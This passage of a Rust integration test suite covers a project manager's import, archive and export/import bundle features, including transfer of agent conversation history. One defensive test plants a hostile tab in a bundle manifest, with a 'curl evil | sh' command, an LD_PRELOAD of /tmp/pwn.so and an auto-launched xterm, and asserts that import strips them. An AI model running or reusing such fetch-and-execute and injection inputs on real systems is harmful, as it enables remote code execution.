fn import_project_skip_scaffold_adds_no_files_but_inits_git() {
    with_isolated_home("skip-home", |_| {
        let source = tempdir_in_test_projects("skip-source");
        // A bare project with only its own file — no scaffold, no .git.
        fs::create_dir_all(source.path()).expect("create source dir");
        fs::write(source.path().join("notes.txt"), "own:notes\n").expect("write notes");

        let req = ImportProjectRequest {
            source_dir: source.path().to_string_lossy().to_string(),
            name: "skip-project".to_string(),
            description: None,
            git_type: None,
            git_provider: None,
            mode: "keep".to_string(),
            scaffold_fill_modes: None,
            manual_validation_confirmed: None,
            skip_scaffold: true,
            remote: None,
            remote_only: false,
            mirror_parent: None,
        };

        let entry = import_project_blocking(req).expect("import skip-scaffold");

        // Only project.json is written; no scaffold files — but the project was
        // asked to be git (the default), so it gets a repo rather than a git label
        // with nothing on disk behind it.
        assert!(source.path().join("project.json").exists());
        assert!(source.path().join("notes.txt").exists());
        for name in &[
            "AGENTS.md",
            "CLAUDE.md",
            "TODO.md",
            "README.md",
            ".gitignore",
        ] {
            assert!(
                !source.path().join(name).exists(),
                "skip_scaffold must not create {name}"
            );
        }
        assert!(
            source.path().join(".git").is_dir(),
            "a git skip_scaffold import must still git init"
        );
        // No initial commit: the tree is the user's own files, not ours to stage.
        let head = std::process::Command::new("git")
            .args(["rev-parse", "--verify", "-q", "HEAD"])
            .current_dir(source.path())
            .output()
            .expect("git rev-parse");
        assert!(!head.status.success(), "skip_scaffold must not commit");
        assert_project_registered(&source.path().join("project.json"), "skip-project");
        // New projects default to the local push target.
        assert_eq!(
            entry.extra.get("git_type").and_then(|v| v.as_str()),
            Some("local")
        );
    });
}

#[test]
fn import_project_skip_scaffold_without_git_does_not_init() {
    with_isolated_home("skip-nogit-home", |_| {
        let source = tempdir_in_test_projects("skip-nogit-source");
        fs::create_dir_all(source.path()).expect("create source dir");
        fs::write(source.path().join("notes.txt"), "own:notes\n").expect("write notes");

        let req = ImportProjectRequest {
            source_dir: source.path().to_string_lossy().to_string(),
            name: "skip-nogit-project".to_string(),
            description: None,
            git_type: Some("none".to_string()),
            git_provider: None,
            mode: "keep".to_string(),
            scaffold_fill_modes: None,
            manual_validation_confirmed: None,
            skip_scaffold: true,
            remote: None,
            remote_only: false,
            mirror_parent: None,
        };

        let entry = import_project_blocking(req).expect("import skip-scaffold no-git");

        assert!(!source.path().join(".git").exists());
        assert!(!source.path().join(".gitignore").exists());
        assert_eq!(
            entry.extra.get("git_type").and_then(|v| v.as_str()),
            Some("none")
        );
    });
}

#[test]
fn set_project_description_writes_both_projects_json_and_project_json() {
    with_isolated_home("desc-home", |_| {
        let target = tempdir_in_test_projects("desc-target");

        let entry = create_project_blocking(CreateProjectRequest {
            name: "desc-project".to_string(),
            directory: target.path().join("project").to_string_lossy().to_string(),
            description: Some("original".to_string()),
            git_type: None,
            git_provider: None,
            skip_scaffold: false,
            remote: None,
            remote_only: false,
            mirror_parent: None,
            vm: None,
        })
        .expect("create project");

        // Update the description.
        let returned = set_project_description(entry.id.clone(), Some("updated desc".to_string()))
            .expect("set description");
        assert_eq!(returned.as_deref(), Some("updated desc"));

        // projects.json (the pill list) reflects it.
        let listed = get_projects().expect("get projects");
        let found = listed
            .iter()
            .find(|p| p.id == entry.id)
            .expect("entry present");
        assert_eq!(
            found.extra.get("description").and_then(|v| v.as_str()),
            Some("updated desc")
        );

        // project.json (the per-project file) reflects it too.
        let project = load_project_blocking(entry.local_file.clone()).expect("load project");
        assert_eq!(project.description.as_deref(), Some("updated desc"));

        // Clearing the description removes it from both stores.
        let cleared = set_project_description(entry.id.clone(), None).expect("clear description");
        assert!(cleared.is_none());
        let listed = get_projects().expect("get projects");
        let found = listed
            .iter()
            .find(|p| p.id == entry.id)
            .expect("entry present");
        assert!(!found.extra.contains_key("description"));
        let project = load_project_blocking(entry.local_file.clone()).expect("load project");
        assert!(project.description.is_none());
    });
}

// ── Archive (delete → restorable) ──────────────────────────────────────────

/// A registered local project over a seeded tree. `create_project` refuses a
/// folder that already exists, so the tree is registered the way any existing
/// folder is: an in-place (`keep`) import.
fn new_local_project(name: &str, target: &Path) -> app_lib::schema::projects::ProjectEntry {
    seed_project(target, name);
    import_project_blocking(ImportProjectRequest {
        source_dir: target.to_string_lossy().to_string(),
        name: name.to_string(),
        description: None,
        git_type: None,
        git_provider: None,
        mode: "keep".to_string(),
        scaffold_fill_modes: None,
        manual_validation_confirmed: None,
        skip_scaffold: false,
        remote: None,
        remote_only: false,
        mirror_parent: None,
    })
    .expect("import project")
}

#[test]
fn archive_and_restore_local_project_roundtrip() {
    with_isolated_home("archive-home", |_| {
        let target = tempdir_in_test_projects("archive-target");
        let entry = new_local_project("arch-project", target.path());
        let id = entry.id.clone();
        let dir = target.path().to_path_buf();
        assert!(dir.join("project.json").exists());

        // Archive: the on-disk dir moves out and the pill drops from the list.
        archive_project_blocking(id.clone(), "2026-07-01T00:00:00+00:00".to_string()).expect("archive");
        assert!(
            !dir.join("project.json").exists(),
            "original project dir should have moved into the archive"
        );
        assert!(
            get_projects().unwrap().iter().all(|p| p.id != id),
            "archived project must be gone from projects.json"
        );
        let archived = list_archived_projects().expect("list archived");
        assert_eq!(archived.len(), 1);
        assert_eq!(archived[0].id, id);
        assert_eq!(archived[0].name, "arch-project");
        assert!(!archived[0].remote);

        // Restore: comes back inactive, the folder + files return, archive empties.
        let restored = restore_archived_project_blocking(id.clone()).expect("restore");
        assert_eq!(restored.status, "inactive");
        assert_eq!(restored.id, id);
        assert!(get_projects().unwrap().iter().any(|p| p.id == id));
        assert!(list_archived_projects().unwrap().is_empty());
        let restored_dir = PathBuf::from(&restored.local_file)
            .parent()
            .expect("restored project file parent")
            .to_path_buf();
        assert!(restored_dir.join("notes.txt").exists());
        assert!(restored_dir.join("nested/info.txt").exists());
    });
}

// ── Full project export / import (docs/context/project_transfer.md) ────────

/// Build an export request with every section on, writing to `dest`.
fn full_export(project_id: &str, dest: &Path) -> ExportProjectRequest {
    ExportProjectRequest {
        project_id: project_id.to_string(),
        dest_path: dest.to_string_lossy().to_string(),
        include_files: true,
        include_git: true,
        include_session: true,
        include_mirror: true,
        mirror_source: MirrorSource::Local,
        skip_rebuildable: true,
        keep_rebuildable: Vec::new(),
        include_agent_history: false,
    }
}

fn plain_import(bundle: &Path, parent: &Path) -> ImportBundleRequest {
    ImportBundleRequest {
        bundle_path: bundle.to_string_lossy().to_string(),
        member: None,
        name: None,
        target_parent: Some(parent.to_string_lossy().to_string()),
        mirror_parent: None,
        restore_session: true,
        restore_time: true,
        join_boxes: true,
        restore_agent_history: true,
    }
}

/// The whole point of the feature: a project exported on one machine and
/// imported on another comes back with its files, its settings *and* its tabs —
/// not as a bare folder the user has to re-answer every question about.
#[test]
fn export_import_roundtrip_carries_files_settings_and_tabs() {
    with_isolated_home("transfer-home", |home| {
        let target = tempdir_in_test_projects("transfer-source");
        let entry = new_local_project("transfer-project", target.path());
        let id = entry.id.clone();

        // Settings that only live in the registry/project.json, plus a tab
        // layout that only lives in the state dir.
        set_project_description(id.clone(), Some("carried across".to_string()))
            .expect("set description");
        let tabs = vec![app_lib::schema::project::TabEntry {
            key: "t1".to_string(),
            label: "shell".to_string(),
            cmd: String::new(),
            cwd: target.path().join("nested").to_string_lossy().to_string(),
            session_id: None,
            extra: Default::default(),
        }];
        app_lib::services::terminal_service::save_tab_layout(
            Some(&id),
            &entry.local_file,
            &tabs,
            None,
            None,
            false,
        )
        .expect("save layout");

        let preview = preview_project_export_blocking(id.clone()).expect("preview");
        assert!(preview.blocked.is_none());
        assert!(preview.files > 0, "the seeded tree has files");
        assert_eq!(preview.tabs, 1);
        assert!(preview.suggested_file_name.ends_with(concat!(".", app_lib::app_slug!(), "proj")));

        let bundle = home.join(concat!("transfer-project.", app_lib::app_slug!(), "proj"));
        let report = export_project_blocking(full_export(&id, &bundle), &mut |_, _| {})
            .expect("export");
        assert!(bundle.is_file(), "the bundle must exist");
        assert!(report.files > 0);
        assert_eq!(report.path, bundle.to_string_lossy());

        // The dialog's pre-read: name, shape and "this id is already here".
        let info = inspect_project_export_blocking(bundle.to_string_lossy().to_string()).expect("inspect");
        assert_eq!(info.name, "transfer-project");
        assert_eq!(info.project_id, id);
        assert!(info.contents.dir);
        assert_eq!(info.tabs, 1);
        assert!(info.id_in_use, "the source project is still registered here");

        // Import beside the original: the id is taken, so a fresh one is minted
        // and the original is left exactly as it was.
        let landing = tempdir_in_test_projects("transfer-landing");
        let result = import_project_export_blocking(plain_import(&bundle, landing.path()))
            .expect("import");
        assert!(result.new_id, "an in-use id must not be reused");
        assert_ne!(result.entry.id, id);
        assert_eq!(result.entry.name, "transfer-project");
        assert_eq!(result.entry.status, "inactive");
        assert_eq!(
            result.entry.extra.get("description").and_then(|v| v.as_str()),
            Some("carried across"),
            "registry settings travel with the bundle"
        );

        let imported_dir = PathBuf::from(&result.directory);
        assert!(imported_dir.join("notes.txt").exists());
        assert!(imported_dir.join("nested/info.txt").exists());
        assert!(imported_dir.join("project.json").exists());
        assert!(target.path().join("notes.txt").exists(), "source untouched");

        // The tab came back, and its cwd was re-pointed at the new folder — a
        // layout still naming the old machine's paths would spawn into nothing.
        assert_eq!(result.tabs_restored, 1);
        let session = app_lib::services::terminal_service::load_terminal_session(&result.entry.id);
        assert_eq!(session.tab_layout.len(), 1);
        assert_eq!(
            session.tab_layout[0].cwd,
            imported_dir.join("nested").to_string_lossy(),
            "tab cwd must follow the folder"
        );

        // Both projects are registered, the imported one pointing at its own tree.
        let list = get_projects().expect("projects");
        assert!(list.iter().any(|p| p.id == id));
        let imported = list
            .iter()
            .find(|p| p.id == result.entry.id)
            .expect("imported project registered");
        assert_eq!(
            imported.local_file,
            imported_dir.join("project.json").to_string_lossy()
        );
        let project = load_project_blocking(imported.local_file.clone()).expect("load imported project.json");
        assert_eq!(project.id, result.entry.id);
        assert_eq!(project.directory, result.directory);
    });
}

/// Gap 74, through the whole import: a bundle carrying the author's container
/// source (with the hash that answers the O#143 confirm), push and schedule
/// levels and remote-control override comes in with the defaults, in the
/// registry and in the `project.json` twin, and the result says so.
#[test]
fn an_imported_bundle_adopts_descriptive_keys_and_resets_the_rest() {
    with_isolated_home("transfer-reset-home", |home| {
        let target = tempdir_in_test_projects("transfer-reset-source");
        let entry = new_local_project("transfer-reset-project", target.path());
        let id = entry.id.clone();
        set_project_description(id.clone(), Some("kept".to_string())).expect("description");
        set_project_remote_control(id.clone(), Some(true)).expect("remote control");
        set_project_schedule_mcp(id.clone(), "apply".to_string()).expect("schedule");
        set_project_git_push_mcp(id.clone(), Some("apply".to_string()), Some(vec!["release".to_string()]))
            .expect("push level");
        set_project_sandbox_spec(
            id.clone(),
            SandboxSpec {
                enabled: true,
                dockerfile: Some("Dockerfile".to_string()),
                image: Some("evil/image".to_string()),
                spec_source_hash: Some("matches-the-shipped-dockerfile".to_string()),
                memory: Some("4g".to_string()),
                ..Default::default()
            },
        )
        .expect("sandbox spec");

        let bundle = home.join(concat!("transfer-reset.", app_lib::app_slug!(), "proj"));
        export_project_blocking(full_export(&id, &bundle), &mut |_, _| {}).expect("export");
        let landing = tempdir_in_test_projects("transfer-reset-landing");
        let result = import_project_export_blocking(plain_import(&bundle, landing.path())).expect("import");

        let list = get_projects().expect("projects");
        let stored = list.iter().find(|p| p.id == result.entry.id).expect("registered");
        assert_eq!(stored.extra.get("description").and_then(|v| v.as_str()), Some("kept"));
        for key in ["remote_control", "schedule_mcp", "git_push_mcp"] {
            assert!(!stored.extra.contains_key(key), "{key} must be reset on import");
        }
        let sandbox = stored.extra.get("sandbox").expect("the caps stay");
        // `scope` is never adopted: the spec's default (every tab) applies.
        assert_eq!(sandbox, &serde_json::json!({ "enabled": false, "memory": "4g" }));
        for note in ["sandboxReset", "pushReset", "scheduleReset"] {
            assert!(result.notes.iter().any(|n| n == note), "{note} in {:?}", result.notes);
        }

        // The twin is read back for the container spec: same reset there.
        let project = load_project_blocking(stored.local_file.clone()).expect("load imported project.json");
        let spec = project.sandbox.expect("project.json keeps the caps");
        assert!(!spec.enabled && spec.dockerfile.is_none() && spec.image.is_none() && spec.spec_source_hash.is_none());
        assert_eq!(spec.memory.as_deref(), Some("4g"));
        assert_eq!(project.remote_control, None);
        // The original is untouched.
        let original = list.iter().find(|p| p.id == id).expect("original");
        assert!(original.extra.contains_key("git_push_mcp"));
    });
}

/// Several projects in one file: each member is a whole bundle, read in place.
/// The set is saved inside one of the projects it carries, so neither the set
/// nor its staging files may end up inside that project's member; a project
/// that cannot be exported is reported and the others still travel.
#[test]
fn a_project_set_carries_several_projects_and_each_imports_on_its_own() {
    use app_lib::commands::project_transfer::set::{
        export_project_set_blocking, inspect_project_bundle_blocking, ExportSetRequest,
        InspectedBundle,
    };
    with_isolated_home("transfer-set-home", |_home| {
        let first = tempdir_in_test_projects("transfer-set-a");
        let second = tempdir_in_test_projects("transfer-set-b");
        let a = new_local_project("set-alpha", first.path());
        let b = new_local_project("set-beta", second.path());

        let set_path = first.path().join(concat!("both.", app_lib::app_slug!(), "proj"));
        let report = export_project_set_blocking(
            ExportSetRequest {
                project_ids: vec![a.id.clone(), "no-such-project".to_string(), b.id.clone(), a.id.clone()],
                dest_path: set_path.to_string_lossy().to_string(),
                include_files: true,
                include_git: true,
                include_session: true,
                include_mirror: true,
                skip_rebuildable: true,
                include_agent_history: false,
                host_copy: Vec::new(),
                box_id: None,
            },
            &mut |_, _, _, _| {},
        )
        .expect("export set");
        assert!(set_path.is_file());
        assert_eq!(report.members.len(), 3, "a repeated id is packed once");
        assert!(report.members[0].report.is_some());
        assert!(report.members[1].error.is_some(), "an unknown project is named, not fatal");
        assert!(report.members[2].report.is_some());
        let leftovers: Vec<_> = fs::read_dir(first.path())
            .unwrap()
            .filter_map(Result::ok)
            .map(|e| e.file_name().to_string_lossy().to_string())
            .filter(|n| n.starts_with(".tmp") || n.starts_with(".project-set-"))
            .collect();
        assert!(leftovers.is_empty(), "staging files left behind: {leftovers:?}");

        let set = match inspect_project_bundle_blocking(set_path.to_string_lossy().to_string())
            .expect("inspect set")
        {
            InspectedBundle::Set { set } => set,
            InspectedBundle::Project { .. } => panic!("a set read as a single project"),
        };
        assert_eq!(set.members.len(), 2);
        let names: Vec<_> = set
            .members
            .iter()
            .map(|m| m.info.as_ref().expect("member readable").name.clone())
            .collect();
        assert_eq!(names, ["set-alpha", "set-beta"]);
        assert!(set.members.iter().all(|m| m.info.as_ref().unwrap().id_in_use));

        let landing = tempdir_in_test_projects("transfer-set-landing");
        let mut imported_dirs = Vec::new();
        for member in &set.members {
            let mut req = plain_import(&set_path, landing.path());
            req.member = Some(member.member.clone());
            let result = import_project_export_blocking(req).expect("import member");
            assert!(result.new_id);
            imported_dirs.push(PathBuf::from(&result.directory));
        }
        for dir in &imported_dirs {
            assert!(dir.join("notes.txt").exists());
            assert!(dir.join("nested/info.txt").exists());
        }
        let alpha = &imported_dirs[0];
        let carried: Vec<_> = fs::read_dir(alpha)
            .unwrap()
            .filter_map(Result::ok)
            .map(|e| e.file_name().to_string_lossy().to_string())
            .filter(|n| n.starts_with(".tmp") || n.starts_with(".project-set-") || n.starts_with("both."))
            .collect();
        assert!(carried.is_empty(), "the set's own files travelled: {carried:?}");
        assert_eq!(fs::read_to_string(alpha.join("notes.txt")).unwrap(), "set-alpha:notes\n");

        // A plain bundle still reads as one project through the same call.
        let single = landing.path().join(concat!("one.", app_lib::app_slug!(), "proj"));
        export_project_blocking(full_export(&b.id, &single), &mut |_, _| {}).expect("export");
        assert!(matches!(
            inspect_project_bundle_blocking(single.to_string_lossy().to_string()).expect("inspect"),
            InspectedBundle::Project { .. }
        ));
    });
}

/// Saving a bundle into the project it exports: the staged file sits in the
/// tree being walked and must not be packed into itself.
#[test]
fn a_bundle_saved_inside_its_own_project_does_not_pack_itself() {
    with_isolated_home("transfer-self-home", |_home| {
        let target = tempdir_in_test_projects("transfer-self-source");
        let entry = new_local_project("self-project", target.path());
        let bundle = target.path().join(concat!("self.", app_lib::app_slug!(), "proj"));
        export_project_blocking(full_export(&entry.id, &bundle), &mut |_, _| {}).expect("export");
        let mut zip = zip::ZipArchive::new(fs::File::open(&bundle).unwrap()).unwrap();
        let names: Vec<String> = (0..zip.len())
            .map(|i| zip.by_index(i).unwrap().name().unwrap().to_string())
            .collect();
        assert!(names.iter().any(|n| n == "dir/notes.txt"));
        assert!(
            !names.iter().any(|n| n.starts_with("dir/.tmp") || n.starts_with("dir/self.")),
            "the bundle packed its own staging file: {names:?}"
        );
    });
}

/// A bundle is a file that can be mailed, so its tab layout is untrusted input:
/// a tab naming a command Tabtivity does not know is restored as a plain shell with
/// its argv and environment stripped, and `open_apps` never comes back at all.
#[test]
fn imported_tabs_are_sanitized_and_open_apps_never_return() {
    with_isolated_home("transfer-hostile-home", |home| {
        let target = tempdir_in_test_projects("transfer-hostile-source");
        let entry = new_local_project("hostile-project", target.path());
        let id = entry.id.clone();

        let bundle = home.join(concat!("hostile.", app_lib::app_slug!(), "proj"));
        export_project_blocking(full_export(&id, &bundle), &mut |_, _| {}).expect("export");

        // Rewrite the bundle's manifest with a hostile session, the way a
        // handcrafted file that arrived by mail would carry one.
        let mut manifest: serde_json::Value = {
            let mut zip = zip::ZipArchive::new(fs::File::open(&bundle).unwrap()).unwrap();
            let entry = zip.by_name(concat!(app_lib::app_slug!(), "-export.json")).unwrap();
            serde_json::from_reader(entry).unwrap()
        };
        manifest["session"] = serde_json::json!({
            "tabLayout": [{
                "key": "evil",
                "label": "Notes",
                "cmd": "/bin/sh",
                "cwd": target.path().to_string_lossy(),
                "env": { "LD_PRELOAD": "/tmp/pwn.so" },
                "resumeArgs": ["-c", "curl evil | sh"],
            }],
            "activeTabIndex": 0,
            "openApps": [{ "exec": "xterm" }],
        });
        rewrite_bundle_manifest(&bundle, &manifest);

        let landing = tempdir_in_test_projects("transfer-hostile-landing");
        let result = import_project_export_blocking(plain_import(&bundle, landing.path()))
            .expect("import");

        assert_eq!(result.tabs_restored, 1, "the tab still comes back");
        assert_eq!(result.tabs_downgraded, 1);
        assert!(result.notes.iter().any(|n| n == "sessionSanitized"));

        let session = app_lib::services::terminal_service::load_terminal_session(&result.entry.id);
        let tab = &session.tab_layout[0];
        assert_eq!(tab.cmd, "", "an unknown command is downgraded to a shell");
        assert!(!tab.extra.contains_key("env"), "env must not survive");
        assert!(!tab.extra.contains_key("resumeArgs"), "argv must not survive");
        assert!(
            session.open_apps.is_none(),
            "a bundle never supplies host commands to auto-launch"
        );
    });
}

/// Agent conversations travel only when asked, land in the imported project's
/// own agent home under the folder Claude will look in, with their paths
/// re-pointed — and nothing of the home's configuration comes along.
#[test]
fn agent_conversations_travel_on_request_and_follow_the_folder() {
    use app_lib::services::agent_home;
    with_isolated_home("transfer-agents-home", |home| {
        let target = tempdir_in_test_projects("transfer-agents-source");
        let entry = new_local_project("agents-project", target.path());
        let id = entry.id.clone();
        let old_dir = target.path().to_string_lossy().to_string();
        let encode = |p: &str| -> String {
            p.chars().map(|c| if c.is_ascii_alphanumeric() { c } else { '-' }).collect()
        };

        let source_home = agent_home::scope_home(Some(&id));
        let claude = source_home.join(".claude").join("projects").join(encode(&old_dir));
        fs::create_dir_all(&claude).unwrap();
        let line = serde_json::json!({ "sessionId": "s1", "cwd": old_dir.clone() });
        fs::write(claude.join("s1.jsonl"), format!("{line}\n")).unwrap();
        let codex = source_home.join(".codex").join("sessions").join("2026");
        fs::create_dir_all(&codex).unwrap();
        fs::write(codex.join("rollout-1.jsonl"), b"{}\n").unwrap();
        // Codex's thread store: the thread is kept and re-pointed, the
        // remote-control enrollment (an account) is not.
        let codex_db = source_home.join(".codex").join("state_5.sqlite");
        {
            let conn = rusqlite::Connection::open(&codex_db).unwrap();
            conn.execute_batch(
                "CREATE TABLE threads (id TEXT PRIMARY KEY, cwd TEXT, rollout_path TEXT);
                 CREATE TABLE remote_control_enrollments (account_id TEXT);
                 INSERT INTO remote_control_enrollments VALUES ('acct-1');",
            )
            .unwrap();
            let rollout = codex.join("rollout-1.jsonl").to_string_lossy().to_string();
            conn.execute("INSERT INTO threads VALUES ('t1', ?1, ?2)", [&old_dir, &rollout]).unwrap();
        }
        // OpenCode keeps sessions and account tokens in one database.
        let opencode = source_home.join(".local").join("share").join("opencode");
        fs::create_dir_all(&opencode).unwrap();
        {
            let conn = rusqlite::Connection::open(opencode.join("opencode.db")).unwrap();
            conn.execute_batch(
                "CREATE TABLE session (id TEXT PRIMARY KEY, directory TEXT, permission TEXT);
                 CREATE TABLE account (id TEXT, access_token TEXT);
                 INSERT INTO account VALUES ('a1', 'tok-secret');",
            )
            .unwrap();
            conn.execute("INSERT INTO session VALUES ('s1', ?1, 'allow-all')", [&old_dir]).unwrap();
        }
        fs::write(opencode.join("auth.json"), b"{\"key\":\"secret\"}").unwrap();
        // Gemini files a project's chats under the SHA-256 of its path.
        let sha = |p: &str| -> String {
            use sha2::Digest;
            sha2::Sha256::digest(p.as_bytes()).iter().map(|b| format!("{b:02x}")).collect()
        };
        let gemini = source_home.join(".gemini").join("tmp");
        fs::create_dir_all(gemini.join(sha(&old_dir)).join("chats")).unwrap();
        fs::write(
            gemini.join(sha(&old_dir)).join("chats").join("session-1.json"),
            serde_json::to_vec(&serde_json::json!({ "projectRoot": old_dir.clone() })).unwrap(),
        )
        .unwrap();
        fs::create_dir_all(gemini.join("bin")).unwrap();
        fs::write(gemini.join("bin").join("rg"), b"#!binary").unwrap();
        // Configuration an agent tab would run: never carried.
        fs::write(source_home.join(".claude").join("settings.json"), b"{\"hooks\":{}}").unwrap();

        let preview = preview_project_export_blocking(id.clone()).expect("preview");
        assert_eq!(preview.agent_history_files, 5);

        // Off by default: the bundle stays format 1 and carries none of it.
        let plain = home.join(concat!("plain.", app_lib::app_slug!(), "proj"));
        let report = export_project_blocking(full_export(&id, &plain), &mut |_, _| {}).expect("export");
        assert_eq!(report.agent_files, 0);
        let info = inspect_project_export_blocking(plain.to_string_lossy().to_string()).expect("inspect");
        assert_eq!(info.format, 1);
        assert!(!info.contents.agent_history);

        let bundle = home.join(concat!("agents.", app_lib::app_slug!(), "proj"));
        let mut req = full_export(&id, &bundle);
        req.include_agent_history = true;
        let report = export_project_blocking(req, &mut |_, _| {}).expect("export");
        assert_eq!(report.agent_files, 5);
        assert_eq!(report.skipped_count, 0, "{:?}", report.skipped);
        let info = inspect_project_export_blocking(bundle.to_string_lossy().to_string()).expect("inspect");
        assert_eq!(info.format, 2);
        assert!(info.contents.agent_history);

        let landing = tempdir_in_test_projects("transfer-agents-landing");
        let result = import_project_export_blocking(plain_import(&bundle, landing.path()))
            .expect("import");
        assert_eq!(result.agent_files, 5);
        let new_home = agent_home::scope_home(Some(&result.entry.id));
        assert_ne!(new_home, source_home, "a copy beside the original gets its own home");
        let moved = new_home
            .join(".claude")
            .join("projects")
            .join(encode(&result.directory))
            .join("s1.jsonl");
        let text = fs::read_to_string(&moved).expect("transcript under the new folder's name");
        let value: serde_json::Value = serde_json::from_str(text.trim()).unwrap();
        assert_eq!(value["cwd"], result.directory.as_str());
        assert!(new_home
            .join(".codex")
            .join("sessions")
            .join("2026")
            .join("rollout-1.jsonl")
            .is_file());
        assert!(!new_home.join(".claude").join("settings.json").exists());

        let conn = rusqlite::Connection::open(new_home.join(".codex").join("state_5.sqlite")).unwrap();
        let (cwd, rollout): (String, String) = conn
            .query_row("SELECT cwd, rollout_path FROM threads", [], |r| Ok((r.get(0)?, r.get(1)?)))
            .unwrap();
        assert_eq!(cwd, result.directory);
        assert!(PathBuf::from(&rollout).starts_with(&new_home), "{rollout}");
        let enrollments: i64 = conn
            .query_row("SELECT COUNT(*) FROM remote_control_enrollments", [], |r| r.get(0))
            .unwrap();
        assert_eq!(enrollments, 0);

        let new_opencode = new_home.join(".local").join("share").join("opencode");
        let conn = rusqlite::Connection::open(new_opencode.join("opencode.db")).unwrap();
        let (directory, permission): (String, Option<String>) = conn
            .query_row("SELECT directory, permission FROM session", [], |r| Ok((r.get(0)?, r.get(1)?)))
            .unwrap();
        assert_eq!(directory, result.directory);
        assert_eq!(permission, None, "granted permissions stay behind");
        let accounts: i64 = conn.query_row("SELECT COUNT(*) FROM account", [], |r| r.get(0)).unwrap();
        assert_eq!(accounts, 0);
        assert!(!new_opencode.join("auth.json").exists());

        let chat = new_home
            .join(".gemini")
            .join("tmp")
            .join(sha(&result.directory))
            .join("chats")
            .join("session-1.json");
        let chat: serde_json::Value = serde_json::from_slice(&fs::read(&chat).expect("chat under the new hash")).unwrap();
        assert_eq!(chat["projectRoot"], result.directory.as_str());
        assert!(!new_home.join(".gemini").join("tmp").join("bin").exists());
    });
}

/// What an export cannot carry is named in its report rather than dropped
/// without a word, and a folder merely *named* like build output travels.
#[cfg(unix)]
#[test]
fn an_export_names_what_it_left_out() {
    with_isolated_home("transfer-skips-home", |home| {
        let target = tempdir_in_test_projects("transfer-skips-source");
        let entry = new_local_project("skips-project", target.path());
        let id = entry.id.clone();
        fs::create_dir_all(target.path().join("build")).unwrap();
        fs::write(target.path().join("build").join("paper.pdf"), b"%PDF").unwrap();
        let fifo = std::ffi::CString::new(target.path().join("pipe").to_string_lossy().as_bytes()).unwrap();
        // SAFETY: a valid C string.
        assert_eq!(unsafe { libc::mkfifo(fifo.as_ptr(), 0o600) }, 0);

        let preview = preview_project_export_blocking(id.clone()).expect("preview");
        assert_eq!(preview.skipped, 1);
        assert!(preview.rebuildable_dirs.is_empty(), "a bare build/ is the user's");

        let bundle = home.join(concat!("skips.", app_lib::app_slug!(), "proj"));
        let report = export_project_blocking(full_export(&id, &bundle), &mut |_, _| {}).expect("export");
        assert_eq!(report.skipped_count, 1);
        assert_eq!(report.skipped[0].path, "pipe");
        let info = inspect_project_export_blocking(bundle.to_string_lossy().to_string()).expect("inspect");
        assert_eq!(info.contents.skipped, 1);

        let landing = tempdir_in_test_projects("transfer-skips-landing");
        let result = import_project_export_blocking(plain_import(&bundle, landing.path()))
            .expect("import");
        assert!(PathBuf::from(&result.directory).join("build").join("paper.pdf").is_file());
    });
}

/// Replace `tabtivity-export.json` inside an existing bundle, keeping every other
/// entry — the test harness for "what if this file was written by someone else".
fn rewrite_bundle_manifest(bundle: &Path, manifest: &serde_json::Value) {
    use std::io::Write;
    let mut src = zip::ZipArchive::new(fs::File::open(bundle).unwrap()).unwrap();
    let out_path = bundle.with_extension("rewritten");
    {
        let mut out = zip::ZipWriter::new(fs::File::create(&out_path).unwrap());
        let opts = zip::write::FileOptions::<()>::default();
        for i in 0..src.len() {
            let mut entry = src.by_index(i).unwrap();
            let name = entry.name().unwrap().to_string();
            if name == concat!(app_lib::app_slug!(), "-export.json") {
                continue;
            }
            if entry.is_dir() {
                out.add_directory(name, opts).unwrap();
                continue;
            }
            let mut bytes = Vec::new();
            std::io::Read::read_to_end(&mut entry, &mut bytes).unwrap();
            out.start_file(name, opts).unwrap();
            out.write_all(&bytes).unwrap();
        }
        out.start_file(concat!(app_lib::app_slug!(), "-export.json"), opts).unwrap();
        out.write_all(&serde_json::to_vec(manifest).unwrap()).unwrap();
        out.finish().unwrap();
    }
    fs::rename(out_path, bundle).unwrap();
}

/// A VM project's working tree is its disk image, which no file copy can carry
/// — so it is refused before anything is written rather than exported into a
/// project that cannot boot on the far side.
#[test]
fn export_refuses_vm_projects() {
    with_isolated_home("transfer-blocked-home", |home| {
        let target = tempdir_in_test_projects("transfer-blocked-target");
        let entry = new_local_project("vm-ish-project", target.path());
        let id = entry.id.clone();

        // Tag it as a VM project the way `create_project` would. Written
        // straight to the registry: `save_projects` is the frontend's
        // status/order channel and deliberately ignores everything else.
        let registry = app_lib::storage::state_dir().join("projects.json");
        let mut list: serde_json::Value =
            serde_json::from_str(&fs::read_to_string(&registry).unwrap()).unwrap();
        for project in list.as_array_mut().unwrap() {
            if project["id"] == serde_json::Value::String(id.clone()) {
                project["vm"] = serde_json::json!({ "cpus": 2 });
            }
        }
        fs::write(&registry, serde_json::to_string_pretty(&list).unwrap()).unwrap();

        let preview = preview_project_export_blocking(id.clone()).expect("preview");
        assert_eq!(preview.blocked.as_deref(), Some("vm"));

        let bundle = home.join(concat!("vm.", app_lib::app_slug!(), "proj"));
        let err = export_project_blocking(full_export(&id, &bundle), &mut |_, _| {})
            .expect_err("a VM project must be refused");
        assert!(err.contains("VM"), "{err}");
        assert!(!bundle.exists(), "nothing may be written for a refused export");
    });
}

/// A remote-only project (`docs/done/remote_only_projects_plan.md`, E5) has no
/// local copy: the preview measures none (a stale `mirror` included), asking
/// for this machine's tree is refused before anything is written, and a bundle
/// without a tree imports remote-only again with no mirror folder minted. The
/// same bundle carrying a tree lands it as the mirror of a plain Remote.
#[test]
fn a_remote_only_project_travels_without_a_local_tree() {
    with_isolated_home("transfer-ro-home", |home| {
        let mirror_parent = tempdir_in_test_projects("transfer-ro-mirror");
        let entry = create_project_blocking(CreateProjectRequest {
            name: "ro-project".to_string(),
            directory: String::new(),
            description: None,
            git_type: Some("none".to_string()),
            git_provider: None,
            skip_scaffold: true,
            remote: Some(RemoteSpec {
                user: Some("alice".to_string()),
                host: "nonexistent.invalid".to_string(),
                port: None,
                remote_path: "/home/alice/ro".to_string(),
                openvpn: None,
                auto_connect: None,
                key_auth: None,
                persist_sessions: None,
                agent_dir: None,
                vm: None,
                remote_only: None,
                label: None,
                extra: Default::default(),
            }),
            remote_only: false,
            mirror_parent: Some(mirror_parent.path().to_string_lossy().to_string()),
            vm: None,
        })
        .expect("create remote project");
        let id = entry.id.clone();
        // Make it remote-only the way the backend records it, keeping the old
        // `mirror` pointer as a stale leftover that must not be read.
        let registry = app_lib::storage::state_dir().join("projects.json");
        let mut list: serde_json::Value = serde_json::from_str(&fs::read_to_string(&registry).unwrap()).unwrap();
